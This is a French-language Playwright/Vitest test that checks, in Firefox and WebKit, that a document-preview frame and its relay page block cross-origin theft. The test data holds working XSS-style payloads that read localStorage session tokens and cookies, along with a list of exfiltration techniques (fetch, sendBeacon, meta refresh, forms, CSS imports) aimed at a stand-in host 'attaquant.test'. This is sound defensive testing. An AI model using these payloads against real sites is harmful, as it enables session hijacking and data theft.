// R400-Z9 (rejeu multi-moteurs de Z7-1 et Z7-2) — Vérifie les corrections de la page relais (« humalis/apercu.html »)
// et du cadre de garde (« vue document ») dans Firefox et WebKit, en plus de Chromium déjà couvert par z7-1 et z7-2.
//
// Rejouer :
//   NODE_PATH=<node_modules avec playwright> PLAYWRIGHT_BROWSERS_PATH=<cache playwright> npx vitest run tests/revue-400/z9-navigateurs-vue-document.test.ts
import { existsSync, readdirSync } from 'node:fs';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  RAISON_SANS_NAVIGATEUR,
  SANS_NAVIGATEUR,
  construireWeb,
  ecrireStatique,
  playwright,
  programme,
  projetWeb,
  servirEnHttps,
  siteAttaquant,
  siteStatique,
} from './aide-z7.js';

const SITE = 'https://site.test';
const ATTAQUANT = 'https://attaquant.test';

const SOURCE_Z7_1 = programme(
  'page "accueil" :',
  '>variable modele = "<h1 id=t>Bonjour</h1><script>document.getElementById(\'t\').textContent = \'script du document\'</script>"',
  '>titre "Aperçu"',
  '>vue document modele avec description "Aperçu du courriel" et scripts',
);

const VOL = `<script>var lu; try { lu = location.origin + '|' + localStorage.getItem('session') + '|' + document.cookie; } catch (e) { lu = 'refus : ' + e.name; } parent.postMessage('LU ' + lu, '*');<\/script>`;

const pageAttaquant = (bacASable: string | undefined) => `<!doctype html><title>attaquant</title>
<iframe id="relais" ${bacASable === undefined ? '' : `sandbox="${bacASable}"`} src="${SITE}/humalis/apercu.html"></iframe>
<script>
addEventListener('message', (e) => { if (typeof e.data === 'string' && e.data.startsWith('LU ')) document.title = e.data; });
const cadre = document.getElementById('relais');
cadre.addEventListener('load', () => cadre.contentWindow.postMessage(${JSON.stringify(VOL).replace(/</g, '\\u003c')}, '*'));
</script>`;

const SOURCE_Z7_2 = programme(
  'page "accueil" :',
  '>variable modele = "<p>vide</p>"',
  '>titre "Aperçu"',
  '>champ texte long "Modèle" avec valeur modele',
  '>quand l\'utilisateur arrete d\'ecrire dans "Modèle" :',
  '>>changer modele par champ "Modèle"',
  '>vue document modele avec description "Sans scripts" et nom "sans"',
  '>vue document modele avec description "Avec scripts" et scripts et nom "avec"',
);

const PRIVE = '<p id="prive">Code de suivi : 4242</p>';
const fuite = (moyen: string) => `${ATTAQUANT}/${moyen}`;
const MORCEAUX: Record<string, string> = {
  'lien cliqué': `<a id="lien" href="${fuite('lien')}">Voir ma commande</a>`,
  'lien cliqué vers la fenêtre': `<a id="lien" target="_top" href="${fuite('lien-top')}">Voir</a>`,
  'lien cliqué vers un nouvel onglet': `<a id="lien" target="_blank" href="${fuite('lien-onglet')}">Voir</a>`,
  'meta refresh': `<meta http-equiv="refresh" content="0;url=${fuite('meta')}">`,
  'location.href avec le contenu privé': `<script>location.href = '${fuite('script')}?lu=' + encodeURIComponent(document.getElementById('prive').textContent)</script>`,
  'location.replace': `<script>location.replace('${fuite('replace')}')</script>`,
  'formulaire envoyé par script': `<form id="f" action="${fuite('formulaire')}"><input name="a" value="b"></form><script>document.getElementById('f').submit()</script>`,
  'formulaire cliqué': `<form action="${fuite('formulaire-clic')}"><input name="a" value="b"><button id="lien">Envoyer</button></form>`,
  'fenêtre ouverte': `<script>try { window.open('${fuite('fenetre')}') } catch (e) {}</script>`,
  'navigation de la page': `<script>try { top.location = '${fuite('top')}' } catch (e) {}</script>`,
  'navigation du cadre parent': `<script>try { parent.location = '${fuite('parent')}' } catch (e) {}</script>`,
  'fetch, image, balise et police': `<img src="${fuite('image')}"><link rel="stylesheet" href="${fuite('style')}"><link rel="prefetch" href="${fuite('prefetch')}"><script src="${fuite('script.js')}"></script><script>try { fetch('${fuite('fetch')}', { mode: 'no-cors' }).catch(() => {}) } catch (e) {} try { navigator.sendBeacon('${fuite('balise')}', 'x') } catch (e) {}</script>`,
  'cadre, objet et vidéo': `<iframe src="${fuite('cadre')}"></iframe><object data="${fuite('objet')}"></object><embed src="${fuite('embed')}"><video src="${fuite('video')}" autoplay muted></video><audio src="${fuite('audio')}" autoplay></audio>`,
  'cadre imbriqué qui navigue': `<iframe srcdoc="<meta http-equiv='refresh' content='0;url=${fuite('imbrique-meta')}'><script>location.href='${fuite('imbrique')}'</script>"></iframe>`,
  'svg et style': `<svg><image href="${fuite('svg')}"/></svg><style>@import url('${fuite('import')}'); body { background: url('${fuite('fond')}') } @font-face { font-family: f; src: url('${fuite('police')}') } p { font-family: f }</style>`,
};

type LanceurMoteur = {
  launch: (o?: { executablePath?: string }) => Promise<any>;
  executablePath: () => string;
};

/** Cherche un binaire déjà présent dans PLAYWRIGHT_BROWSERS_PATH sans jamais rien télécharger. */
function binaireInstalle(moteur: 'firefox' | 'webkit'): string | undefined {
  const racine = process.env.PLAYWRIGHT_BROWSERS_PATH;
  if (!racine || !existsSync(racine)) return undefined;
  const candidats = readdirSync(racine)
    .filter((nom) => nom.startsWith(`${moteur}-`))
    .sort()
    .reverse();
  for (const dossier of candidats) {
    const base = join(racine, dossier);
    const chemins =
      moteur === 'firefox'
        ? [join(base, 'firefox', 'Nightly.app', 'Contents', 'MacOS', 'firefox'), join(base, 'firefox', 'firefox')]
        : [join(base, 'pw_run.sh')];
    for (const c of chemins) {
      if (existsSync(c)) return c;
    }
  }
  return undefined;
}

async function ouvrirMoteur(moteur: 'firefox' | 'webkit'): Promise<{ navigateur?: any; raison?: string }> {
  const pw = playwright() as Record<string, LanceurMoteur> | undefined;
  if (!pw?.[moteur]) return { raison: RAISON_SANS_NAVIGATEUR };
  const defaut = pw[moteur].executablePath();
  if (existsSync(defaut)) {
    try {
      return { navigateur: await pw[moteur].launch() };
    } catch (erreur) {
      return { raison: `${moteur} inutilisable (${erreur instanceof Error ? erreur.message : String(erreur)})` };
    }
  }
  const autre = binaireInstalle(moteur);
  if (!autre) {
    return { raison: `Binaire ${moteur} absent (révision attendue introuvable dans PLAYWRIGHT_BROWSERS_PATH) : essai sauté.` };
  }
  try {
    return { navigateur: await pw[moteur].launch({ executablePath: autre }) };
  } catch (erreur) {
    return { raison: `${moteur} présent mais incompatible (${erreur instanceof Error ? erreur.message : String(erreur)})` };
  }
}

describe.skipIf(SANS_NAVIGATEUR)('R400-Z9 : rejeu Z7-1 et Z7-2 dans Firefox et WebKit', { timeout: 600_000 }, () => {
  const dossiersZ1: Record<string, string> = {};
  const dossiersZ2: Record<string, string> = {};

  beforeAll(() => {
    dossiersZ1.statique = ecrireStatique('z9-nav-z1-statique', siteStatique(SOURCE_Z7_1));
    dossiersZ1.web = construireWeb('z9-nav-z1-web', projetWeb(SOURCE_Z7_1));
    dossiersZ2.statique = ecrireStatique('z9-nav-z2-statique', siteStatique(SOURCE_Z7_2));
    dossiersZ2.web = construireWeb('z9-nav-z2-web', projetWeb(SOURCE_Z7_2));
  }, 600_000);

  for (const moteur of ['firefox', 'webkit'] as const) {
    describe(`${moteur} — R400-Z7-1 et R400-Z7-2`, () => {
      let navigateur: any;
      let raisonSaut: string | undefined;

      beforeAll(async () => {
        const res = await ouvrirMoteur(moteur);
        navigateur = res.navigateur;
        raisonSaut = res.raison;
      }, 120_000);

      afterAll(async () => {
        await navigateur?.close();
      });

      const sauterSiIndisponible = (ctx: { skip: (msg?: string) => void }) => {
        if (!navigateur) ctx.skip(raisonSaut ?? `${moteur} indisponible`);
      };

      async function attaquerZ1(cible: string, entetes: boolean, bacASable: string | undefined): Promise<string> {
        const contexte = await navigateur.newContext();
        await servirEnHttps(contexte, SITE, dossiersZ1[cible], { entetes });
        await siteAttaquant(contexte, ATTAQUANT, { '/': pageAttaquant(bacASable) });
        const page = await contexte.newPage();
        await page.goto(`${SITE}/`);
        await page.evaluate(() => {
          localStorage.setItem('session', 'jeton-de-la-victime');
          document.cookie = 'compte=victime; Secure; SameSite=None';
        });
        await page.goto(`${ATTAQUANT}/`);
        await page.waitForTimeout(1200);
        const titre = await page.title();
        await contexte.close();
        return titre;
      }

      for (const cible of ['statique', 'web']) {
        it(`Z7-1 (${cible}) : un autre site n'obtient rien via humalis/apercu.html`, async (ctx) => {
          sauterSiIndisponible(ctx);
          for (const entetes of [false, true]) {
            for (const bac of [undefined, 'allow-scripts', 'allow-scripts allow-same-origin']) {
              const lu = await attaquerZ1(cible, entetes, bac);
              expect(lu, `${moteur}/${cible}/entetes=${entetes}/sandbox=${bac}`).not.toContain('jeton-de-la-victime');
              expect(lu).not.toContain(SITE);
            }
          }
        });

        it(`Z7-1 (${cible}) : sur le site, les scripts de vue document tournent sans origine`, async (ctx) => {
          sauterSiIndisponible(ctx);
          const contexte = await navigateur.newContext();
          await servirEnHttps(contexte, SITE, dossiersZ1[cible], { entetes: true });
          const page = await contexte.newPage();
          await page.goto(`${SITE}/`);
          await page.waitForTimeout(1200);
          const textes: string[] = [];
          const origines: string[] = [];
          for (const cadre of page.frames().filter((c: any) => c !== page.mainFrame())) {
            textes.push(await cadre.evaluate(() => document.body?.innerText ?? '').catch(() => ''));
            origines.push(await cadre.evaluate(() => self.origin).catch(() => 'erreur'));
          }
          expect(textes.join('|')).toContain('script du document');
          expect(origines.every((o) => o === 'null'), origines.join(',')).toBe(true);
          await contexte.close();
        });

        for (const [moyen, morceau] of Object.entries(MORCEAUX)) {
          it(`Z7-2 (${cible}, avec _headers) — ${moyen} : rien ne part vers l'attaquant`, async (ctx) => {
            sauterSiIndisponible(ctx);
            const contexte = await navigateur.newContext();
            await servirEnHttps(contexte, SITE, dossiersZ2[cible], { entetes: true });
            const recues = await siteAttaquant(contexte, ATTAQUANT);
            const page = await contexte.newPage();
            await page.goto(`${SITE}/`);
            await page.getByLabel('Modèle').fill(PRIVE + morceau);
            await page.waitForTimeout(1500);
            for (const cadre of page.frames()) {
              if (cadre === page.mainFrame()) continue;
              try { await cadre.click('#lien', { timeout: 300 }); } catch { /* absent */ }
            }
            await page.waitForTimeout(700);
            const cadres = page.frames().map((c: any) => c.url());
            expect(recues, `${moteur}/${cible}/${moyen}`).toEqual([]);
            expect(cadres.filter((c: string) => c.startsWith(ATTAQUANT))).toEqual([]);
            expect(page.url()).toBe(`${SITE}/`);
            expect(contexte.pages().length).toBe(1);
            await contexte.close();
          });
        }

        it(`Z7-2 (${cible}) : isolation scripts/origine et ancres dans le document`, async (ctx) => {
          sauterSiIndisponible(ctx);
          const contexte = await navigateur.newContext();
          const demandes = await servirEnHttps(contexte, SITE, dossiersZ2[cible], { entetes: true });
          const page = await contexte.newPage();
          await page.goto(`${SITE}/`);
          await page.evaluate(() => localStorage.setItem('session', 'jeton-de-la-victime'));
          await page.getByLabel('Modèle').fill(
            `${PRIVE}<p id="s">sans script</p><a id="lien" href="#bas">bas</a><a id="voisin" href="autre.html">autre</a><p id="bas">bas</p><script>var lu; try { lu = String(top.localStorage.getItem('session')) } catch (e) { lu = 'refus' } document.getElementById('s').textContent = 'script : ' + lu + ' : ' + self.origin</script>`,
          );
          await page.waitForTimeout(1500);
          const vus: string[] = [];
          for (const cadre of page.frames()) {
            if (cadre === page.mainFrame()) continue;
            const lu = await cadre.evaluate(() => {
              const prive = document.getElementById('prive');
              return prive ? String(document.getElementById('s')?.textContent ?? '') : '';
            }).catch(() => '');
            if (lu) vus.push(lu);
          }
          expect(vus.filter((v) => v.startsWith('sans script')).length).toBe(1);
          expect(vus.filter((v) => v.startsWith('script : refus : null')).length).toBe(1);
          const avant = demandes.length;
          for (const lien of ['#lien', '#voisin']) {
            for (const cadre of page.frames()) {
              if (cadre !== page.mainFrame()) await cadre.click(lien, { timeout: 300 }).catch(() => {});
            }
            await page.waitForTimeout(300);
          }
          expect(demandes.slice(avant)).toEqual([]);
          await contexte.close();
        });
      }
    });
  }
});
